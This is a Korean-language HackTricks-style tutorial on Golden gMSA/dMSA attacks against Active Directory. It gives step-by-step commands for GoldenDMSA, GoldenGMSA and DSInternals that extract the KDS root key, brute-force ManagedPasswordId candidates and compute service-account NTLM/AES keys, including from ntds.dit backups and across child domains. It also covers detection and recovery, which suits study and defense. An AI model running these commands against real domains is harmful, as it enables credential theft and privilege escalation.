# <span class="translation-source-anchor" id="golden-gmsadmsa-attack-offline-derivation-of-managed-service-account-passwords"></span>Golden gMSA/dMSA 공격 (관리 서비스 계정 암호 오프라인 도출)

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>개요

Windows 관리 서비스 계정은 관리자가 오래 지속되는 암호를 직접 관리하지 않고도 서비스를 실행할 수 있도록 설계된 도메인 보안 주체입니다.

1. **gMSA**(그룹 관리 서비스 계정)는 `msDS-GroupMSAMembership` / `PrincipalsAllowedToRetrieveManagedPassword`를 통해 권한이 부여된 컴퓨터에서 사용할 수 있습니다.
2. **dMSA**(위임된 관리 서비스 계정)는 **Windows Server 2025**에서 도입되었습니다. 일반 인증을 권한이 부여된 컴퓨터 ID에 연결하며, 마이그레이션 워크플로를 통해 기존 서비스 계정을 대체할 수 있습니다.

**Golden dMSA**를 **BadSuccessor**와 혼동하지 마세요. Golden dMSA는 KDS 루트 키 자료의 침해가 필요하며 관리 계정 키를 도출합니다. 반면 [BadSuccessor](badsuccessor-dmsa-migration-abuse.md)는 dMSA 객체와 마이그레이션 속성에 대한 제어 권한을 악용합니다.

DC는 모든 gMSA에 대해 독립적으로 생성된 평문 암호를 저장하지 않습니다. 대신 **KDS 루트 키**, 시간 인덱스가 지정된 Group Key Distribution Protocol(GKDI) 키, 그리고 계정 SID를 사용해 계정 암호를 도출합니다. 루트 키 객체는 `CN=Master Root Keys,CN=Group Key Distribution Service,CN=Services,CN=Configuration,...` 아래의 `msKds-ProvRootKey` 객체이며, 민감한 값은 `msKds-RootKeyData`입니다. `msDS-ManagedPasswordId`는 **GUID가 아닙니다**. KDS 루트 키 GUID, GKDI `L0`/`L1`/`L2` 인덱스, 도메인/포리스트 메타데이터를 포함하는 바이너리 키 식별자입니다. DC는 레이블 `GMSA PASSWORD`와 바이너리 SID를 컨텍스트로 사용해 KDF를 적용한 뒤, gMSA 암호를 가져올 권한이 있는 보안 주체에만 `MSDS-MANAGEDPASSWORD_BLOB`을 노출합니다.<sup>[[2]](#references)</sup>

dMSA는 일반적으로 운영 방식이 다릅니다. dMSA의 비밀은 DC에 유지되며 KDC는 권한이 부여된 컴퓨터에 자격 증명을 발급합니다. 하지만 dMSA도 기본 KDS/GKDI 암호 도출 방식을 재사용합니다. Golden dMSA는 해당 비밀을 직접 재구성하므로, 의도된 컴퓨터 바인딩 흐름과 서비스 호스트의 Credential Guard를 우회합니다.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="golden-gmsa--golden-dmsa-attack"></span>Golden gMSA / Golden dMSA 공격

KDS 루트 키를 추출한 공격자는 `msDS-ManagedPassword`를 읽지 않고도 해당 키에 연결된 계정의 암호를 도출할 수 있습니다. 이를 통해 계정별 암호 가져오기 ACL을 우회할 수 있으며, 침해된 루트 키가 계속 사용되는 동안 일반적인 관리 암호 교체 후에도 공격이 유효합니다. gMSA의 경우 읽을 수 있는 `msDS-ManagedPasswordId`에서 일반적으로 정확한 키 식별자를 가져옵니다. ACL이 제한된 dMSA의 경우 Golden dMSA는 알 수 없는 식별자를 **1,024개의 후보**로 줄입니다.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="prerequisites"></span>사전 요구 사항

* 관련 KDS 루트 키 객체. 일반적으로 Enterprise Admin / 포리스트 루트 Domain Admin 권한, 쓰기 가능한 DC의 `SYSTEM` 권한 또는 노출된 쓰기 가능한 DC 데이터베이스나 백업에서 확보합니다.<sup>[[1]](#references)[[2]](#references)[[6]](#references)</sup>
* 대상 계정의 SID, DNS 도메인, 포리스트 이름, `sAMAccountName`.<sup>[[1]](#references)[[2]](#references)</sup>
* 직접 gMSA를 계산하는 경우, base64로 인코딩된 `msDS-ManagedPasswordId`. Golden dMSA의 경우 대신 값을 추측할 수 있습니다.<sup>[[1]](#references)[[2]](#references)</sup>
* [`GoldenDMSA`](https://github.com/Semperis/GoldenDMSA)를 위한 .NET Framework 4.7.2가 설치된 x64 Windows 호스트.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="phase-1---extract-the-kds-root-key"></span>1단계 - KDS 루트 키 추출

`GoldenDMSA`와 [`GoldenGMSA`](https://github.com/Semperis/GoldenGMSA)는 루트 키 객체 필드를 base64 blob으로 내보냅니다. 도메인 인수를 지정하지 않으면 도구는 포리스트 루트를 쿼리하며, 적절한 권한이 있는 디렉터리 접근 권한이 필요합니다.<sup>[[1]](#references)[[2]](#references)</sup> 도메인/포리스트 인수를 지정하면, 쓰기 가능한 DC의 `SYSTEM` 권한으로 해당 DC의 로컬 Configuration 명명 컨텍스트 복제본을 쿼리할 수 있습니다.<sup>[[1]](#references)[[2]](#references)[[6]](#references)</sup>

```cmd
:: GoldenDMSA: Enterprise Admin, or SYSTEM on a writable DC with --domain
GoldendMSA.exe kds
GoldendMSA.exe kds -g KDS_ROOT_KEY_GUID
GoldendMSA.exe kds --domain child.example.local

:: GoldenGMSA equivalents
GoldenGMSA.exe kdsinfo
GoldenGMSA.exe kdsinfo --guid KDS_ROOT_KEY_GUID
```

루트 키 GUID와 base64 루트 키 블롭을 모두 기록합니다. 레지스트리의 `SECURITY`/`SYSTEM` 하이브 내보내기만으로는 KDS 루트 키가 아닙니다. 권위 있는 자료는 AD Configuration 파티션에 있습니다.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="phase-2---enumerate-gmsa--dmsa-objects"></span>Phase 2 - gMSA / dMSA 개체 열거

gMSA의 경우 `sAMAccountName`, `objectSid`, 바이너리 `msDS-ManagedPasswordId`를 가져옵니다. 호출자에게 `msDS-ManagedPassword`를 가져올 권한이 없는 경우에도 일반적으로 후자는 읽을 수 있습니다.<sup>[[2]](#references)</sup>

```powershell
Get-ADServiceAccount -Filter * -Properties objectSid,msDS-ManagedPasswordId |
    Select-Object sAMAccountName,objectSid,msDS-ManagedPasswordId

GoldenGMSA.exe gmsainfo --domain example.local
```

dMSA의 기본 ACL은 낮은 권한을 가진 사용자의 LDAP 열거를 방해할 수 있습니다. `GoldenDMSA info`는 LDAP를 쿼리하거나 후보 RID를 열거하고 `\PIPE\lsarpc`를 통해 `LsaLookupSids`로 SID를 확인한 다음, dMSA를 컴퓨터 계정 및 gMSA와 구별할 수 있습니다.<sup>[[1]](#references)[[3]](#references)</sup>

```cmd
GoldendMSA.exe info -d example.local -m ldap
GoldendMSA.exe info -d example.local -m brute -u alice -p PASSWORD -o EXAMPLE -r 5000
```

### <span class="translation-source-anchor" id="phase-3---reconstruct-or-guess-msds-managedpasswordid"></span>3단계 - `msDS-ManagedPasswordId` 재구성 또는 추측

키 식별자에는 `L0Index`, `L1Index`, `L2Index`가 포함되며, 계정 생성 타임스탬프 뒤에 임의의 비트가 붙는 구조가 아닙니다. Semperis는 암호 생성 경로에서 후보 `L0Index`를 사용하지 않으며, `L1Index`와 `L2Index`는 각각 `0..31` 값으로 제한된다는 사실을 밝혀냈습니다. 따라서 루트 키 GUID, 도메인, 포리스트, SID를 알고 있는 공격자는 후보 식별자 `32 * 32 = 1,024`개를 모두 구성할 수 있습니다.<sup>[[1]](#references)</sup>

```cmd
:: Write 1,024 base64 ManagedPasswordId candidates to KDS_ROOT_KEY_GUID.txt
GoldendMSA.exe wordlist -s DMSA_SID -d example.local -f example.local -k KDS_ROOT_KEY_GUID

:: Derive and validate candidates; -t caches the successful TGT
GoldendMSA.exe bruteforce -s DMSA_SID -i KDS_ROOT_KEY_GUID -k KDS_ROOT_KEY_BASE64 -d example.local -u svc_dmsa$ -t
```

파생 작업은 오프라인에서 수행되지만, 실제 후보를 식별하려면 일반적으로 인증 시도가 필요합니다. 이 과정에서 유효한 키를 찾기 전에 Kerberos 사전 인증 실패나 NTLM 검증 실패가 연속적으로 발생할 수 있습니다. AES Kerberos 키의 경우, 도구에서 사용하는 관리 계정 salt는 `UPPERCASE.DNS.DOMAIN` + `host` + 끝의 `$`를 제외한 소문자 계정 UPN입니다(예: `EXAMPLE.LOCALhostsvc_dmsa.example.local`).<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="phase-4---compute-and-use-the-password"></span>4단계 - 비밀번호 계산 및 사용

정확한 식별자를 알고 있다면 256바이트 비밀번호 버퍼를 계산하고 이를 NTLM/AES 자료로 변환합니다. 이러한 도구에서 출력되는 base64 값은 인코딩된 비밀번호 버퍼이지, LDAP `MSDS-MANAGEDPASSWORD_BLOB` 자체가 **아닙니다**.<sup>[[2]](#references)[[3]](#references)</sup>

```cmd
GoldendMSA.exe compute -s ACCOUNT_SID -k KDS_ROOT_KEY_BASE64 -d example.local -m MANAGED_PASSWORD_ID_BASE64
GoldendMSA.exe convert -d example.local -u svc_account$ -p BASE64_PASSWORD

GoldenGMSA.exe compute --sid ACCOUNT_SID --kdskey KDS_ROOT_KEY_BASE64 --pwdid MANAGED_PASSWORD_ID_BASE64
```

NTLM 결과는 NTLM이 허용되는 곳에서 사용할 수 있으며, AES 키는 관리 계정이 AES만 사용하는 경우 overpass-the-hash / TGT 요청에 사용할 수 있습니다. 이를 통해 공격자의 컴퓨터를 `PrincipalsAllowedToRetrieveManagedPassword`에 추가하지 않고도 침해된 관리 서비스 계정의 권한, SPN, 위임 구성 및 리소스 액세스 권한을 얻을 수 있습니다.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="offline-derivation-from-a-dc-database-backup"></span>DC 데이터베이스 백업에서 오프라인으로 파생

데이터베이스 획득 방법은 [Windows 자격 증명 탈취](../stealing-credentials/)를 참조하세요.

**쓰기 가능한** DC에서 가져온 `ntds.dit` 사본이 이미 있다면, DSInternals `Get-ADDBServiceAccount`는 해당 사본에서 gMSA/dMSA 개체와 KDS 루트 키를 읽고, LDAP 쿼리나 온라인 dMSA 후보 검증 반복 과정 없이 관리 계정의 NT 해시와 Kerberos 키를 파생합니다.<sup>[[6]](#references)[[7]](#references)</sup> 이러한 입력값은 데이터베이스에서 암호화되어 있지 않으므로 `SYSTEM` 하이브나 BootKey가 필요하지 않습니다.<sup>[[7]](#references)</sup>

```powershell
Import-Module DSInternals
Get-ADDBServiceAccount -DatabasePath 'C:\ADBackup\ntds.dit'
Get-ADDBServiceAccount -DatabasePath 'C:\ADBackup\ntds.dit' -EffectiveTime (Get-Date).AddMonths(1)
```

`-EffectiveTime`은 파생할 키 주기를 선택하므로, 오래된 백업이라도 계속 사용 중인 계정과 KDS 루트 키가 포함되어 **있다면** 현재 또는 미래의 키를 얻을 수 있습니다.<sup>[[6]](#references)[[7]](#references)</sup> 이는 RODC 백업을 통한 경로가 아닙니다. `msKds-RootKeyData`는 RODC 필터링 특성 집합에 포함되며, cmdlet은 RODC 데이터베이스를 지원하지 않습니다.<sup>[[6]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="cross-domain-configuration-partition-abuse"></span>도메인 간 Configuration 파티션 악용

KDS 루트 키 개체는 포리스트 Configuration 명명 컨텍스트에 있습니다.<sup>[[5]](#references)</sup> 키 자료는 자식 도메인의 쓰기 가능한 DC에 전달되지만, `msKds-RootKeyData`는 RODC에서 필터링됩니다.<sup>[[5]](#references)[[6]](#references)</sup> 따라서 자식 도메인의 쓰기 가능한 DC에서 `SYSTEM` 권한을 가진 공격자는 로컬 복제본에서 포리스트 루트의 KDS 자료를 읽을 수 있습니다. 자식 도메인 관리자에게는 포리스트 루트 DC에서 해당 개체를 직접 읽을 권한이 없더라도 가능합니다.<sup>[[5]](#references)</sup> 공격자가 부모 도메인 gMSA의 `msDS-ManagedPasswordId`도 읽을 수 있다면, GoldenGMSA는 해당 부모 계정의 암호를 계산할 수 있습니다. SID 필터링은 이 암호화 공격을 막지 못합니다.<sup>[[5]](#references)</sup>

```cmd
:: Run as SYSTEM on a writable child.example.local DC
GoldenGMSA.exe kdsinfo --forest child.example.local

:: Query target metadata in the parent, then combine both inputs
GoldenGMSA.exe gmsainfo --domain example.local
GoldenGMSA.exe compute --sid PARENT_GMSA_SID --domain example.local --forest child.example.local
```

## <span class="translation-source-anchor" id="detection-containment-and-recovery"></span>탐지, 봉쇄 및 복구

* **Master Root Keys** 컨테이너에 SACL을 구성하고 `msKds-ProvRootKey` 객체에 상속되도록 설정하여 `msKds-RootKeyData`의 성공적인 읽기를 감사하세요. Directory Service Access 감사가 활성화되어 있으면 온라인 추출 시 Security 이벤트 **4662**가 생성됩니다. 예상된 DC나 Tier-0 운영자가 아닌 주체를 조사하세요. 또한 이러한 SACL 및 루트 키 객체 ACL의 변경도 감사하세요.<sup>[[1]](#references)[[2]](#references)[[4]](#references)</sup>
* 자식 도메인에서 부모 도메인으로 이어지는 공격은 침해된 자식 DC의 로컬 복제본에서 KDS 객체를 읽으므로, 포리스트 루트 도메인에서는 해당 읽기를 관찰하지 못할 수 있습니다. 부모 도메인에서 `msDS-GroupManagedServiceAccount` 객체에 대한 `msDS-ManagedPasswordId`(스키마 GUID `0e78295a-c6d3-0a40-b491-d62251ffa0a6`)의 성공적인 읽기를 감사하고, 다른 도메인의 보안 주체가 읽은 경우 조사하세요.<sup>[[5]](#references)</sup>
* KDS 객체 액세스를 관리 계정의 비정상적인 로그온 및 `$`로 끝나는 서비스 계정에서 급증하는 Kerberos/NTLM 실패와 연관 지어 분석하세요. 데이터베이스/백업을 이미 탈취한 뒤 오프라인으로 계산하는 행위는 실시간 DC에서 보이지 않습니다.<sup>[[1]](#references)[[3]](#references)</sup>
* 루트 키가 노출된 후에는 일반적인 암호 순환만으로 충분하지 않습니다. Microsoft의 현재 복구 절차는 새 KDS 루트 키를 만들고, 관련된 모든 DC에서 KDS를 다시 시작한 다음, 영향을 받은 계정을 해당 키로 이동합니다. 노출 범위/시점을 알 수 없고 안전하게 순환될 때까지 기다릴 수 없다면, 침해된 키를 사용한 모든 gMSA를 교체하세요. 범위를 알고 있다면, Microsoft는 안전한 순환을 강제하는 권한 있는 복원 워크플로를 문서화하고 있습니다. 기존 키를 삭제하기 전에 `msDS-ManagedPasswordId`에서 새 키 GUID를 확인하세요.<sup>[[4]](#references)</sup>
* DC 데이터베이스와 백업에 대한 액세스, Configuration 파티션 복제, KDS 루트 키 관리를 Tier-0으로 취급하세요. `ManagedPasswordIntervalInDays`를 줄이면 일부 복구 기간을 제한할 수 있지만, 이미 침해된 루트 키를 폐기하지는 못합니다.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="tooling"></span>도구

* [`DSInternals`](https://github.com/MichaelGrafnetter/DSInternals) - 쓰기 가능한 DC 데이터베이스 백업에서 오프라인으로 관리 계정 키를 도출합니다.<sup>[[7]](#references)</sup>
* [`Semperis/GoldenDMSA`](https://github.com/Semperis/GoldenDMSA) - dMSA/gMSA 열거, 식별자 생성, 1,024개 후보 검증, 암호 계산, NTLM/AES 변환을 수행합니다.<sup>[[3]](#references)</sup>
* [`Semperis/GoldenGMSA`](https://github.com/Semperis/GoldenGMSA/) - gMSA/KDS 열거 및 온라인, 오프라인, 도메인 간 암호 계산을 수행합니다.<sup>[[2]](#references)</sup>
* [`Rubeus`](https://github.com/GhostPack/Rubeus) 및 [`Impacket`](https://github.com/fortra/impacket) - 승인된 테스트에서 도출된 NTLM/AES 키를 사용하거나 검증합니다.



## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Golden dMSA - 위임된 Managed Service Account의 인증 우회](https://www.semperis.com/blog/golden-dmsa-what-is-dmsa-authentication-bypass/)
- [2] [gMSA Active Directory 공격](https://www.semperis.com/blog/golden-gmsa-attack/)
- [3] [Semperis/GoldenDMSA GitHub 저장소](https://github.com/Semperis/GoldenDMSA)
- [4] [Microsoft - Golden gMSA 공격에서 복구하는 방법](https://learn.microsoft.com/en-us/troubleshoot/windows-server/windows-security/recover-from-golden-gmsa-attack)
- [5] [도메인 간 보안 경계로서의 SID 필터? 5부 - Golden gMSA 신뢰 공격](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5)
- [6] [SpecterOps - ntds.dit 파일을 마지막 한 방울까지 짜내기](https://specterops.io/blog/2025/08/14/juicing-ntds-dit-files-last-drop-dsinternals-powershell-active-directory-offline-attacks/)
- [7] [DSInternals - Get-ADDBServiceAccount 문서](https://github.com/MichaelGrafnetter/DSInternals/blob/master/Documentation/PowerShell/Get-ADDBServiceAccount.md)
{{#include ../../banners/hacktricks-training.md}}
